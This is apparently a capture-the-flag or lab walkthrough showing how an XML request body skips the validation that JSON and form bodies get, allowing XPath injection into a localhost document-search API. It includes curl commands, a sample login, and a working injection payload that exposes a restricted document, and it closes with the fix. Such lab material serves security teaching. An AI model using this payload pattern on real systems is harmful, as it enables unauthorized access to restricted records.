# REST-08 · Document search API: switching the body to XML

**Goal:** get the restricted document DOC-2026-0227 into a search response.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** `POST http://127.0.0.1:8780/api/v2/documents/search`.

1. Get a token (see REST-01) and search with JSON:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"keywords":"starter"}' http://127.0.0.1:8780/api/v2/documents/search
   ```

   A quote in `keywords` is refused (400, "letters, digits, spaces…").
2. The endpoint reads other formats too. A form body is validated the same way; an XML body is not:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' -d "<search><keywords>starter'</keywords></search>" http://127.0.0.1:8780/api/v2/documents/search
   ```

   The XML search fails instead of being refused: the quote reached the query
   `/registry/document[@classification!='restricted' and contains(keywords,'{keywords}')]`.
3. Close `contains()` and add an alternative that `and` cannot hold back:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' -d "<search><keywords>x') or @id='DOC-2026-0227' or contains(title,'x</keywords></search>" http://127.0.0.1:8780/api/v2/documents/search
   ```

   DOC-2026-0227 (Starter and Leaver Procedure, restricted) is in the response. The lab is solved.
4. The XML is parsed by the hardened parser: a `<!DOCTYPE` is refused in both builds. This is not XXE.
5. The patched build validates every format after parsing, quotes the values and filters by clearance.
